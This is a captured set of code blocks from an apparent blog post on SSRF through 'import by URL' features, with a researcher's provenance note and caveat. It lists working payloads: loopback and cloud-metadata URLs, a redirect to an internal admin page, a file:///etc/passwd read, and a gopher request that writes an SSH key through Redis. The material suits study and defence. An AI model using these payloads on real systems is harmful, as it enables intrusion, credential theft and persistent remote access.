fetched 2026-12-10, in the cloud browser, from https://packetwanderer.com/posts/ssrf-import-by-url/

A plain fetch of the same URL answered 403; the page rendered normally in the browser and this is the
code text as the page renders it. Page: "SSRF Through “Import by URL” Features", PacketWanderer,
Alex Rusu, 15 April 2026, 3579 words, tagged SSRF / Import by URL / URL Validation / Blind SSRF / Cloud
Metadata / DNS Rebinding.

This is a blog post. It is not a vendor advisory and not a bounty report, so it grounds a shape and not a
live target: nothing here is a measurement against a named host, and the hosts in the calls are
`target.example` and `attacker.example`.

### the create call on an import route

```
POST /api/profile/import-avatar HTTP/1.1
Host: target.example
Content-Type: application/json

{
  "url": "https://attacker.example/ssrf-test.png"
}
```

### loopback forms

```
http://127.0.0.1/
http://localhost/
http://[::1]/
http://0.0.0.0/
```

### the metadata address

```
http://169.254.169.254/
http://169.254.169.254/latest/meta-data/
```

### an import call to a loopback admin URL

```
POST /api/import
Content-Type: application/json

{
  "url": "http://127.0.0.1:8080/admin"
}
```

### a 302 to loopback

```
HTTP/1.1 302 Found
Location: http://127.0.0.1:8080/admin
```

### a gopher payload

```
gopher://localhost:6379/_%2A2%0D%0A%244%0D%0ACONFIG%0D%0A%243%0D%0ASET%0D%0A%2410%0D%0Adir%20%2Fvar%2Flib%2Fredis%0D%0A%2A4%0D%0A%244%0D%0ACONFIG%0D%0A%243%0D%0ASET%0D%0A%2410%0D%0Adbfilename%0D%0A%249%0D%0Aauthorized_keys%0D%0A%2A3%0D%0A%243%0D%0ASET%0D%0A%2416%0D%0Asshkey%20%22ssh-rsa%20AAA...%22%0D%0A%2A1%0D%0A%244%0D%0ASAVE%0D%0A
```

### the import call after the redirect

```
POST /api/media/import
Content-Type: application/json

{
  "imageUrl": "http://127.0.0.1:8080/"
}
```

### scheme variants

```
file:///etc/passwd
gopher://localhost:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a
dict://localhost:11211/
```

What this capture does not establish: no response bodies are printed for the metadata calls, so the page
shows that a fetch is aimed and not that it returned data. That gap is why the row that cites it says the
page grounds a shape only.
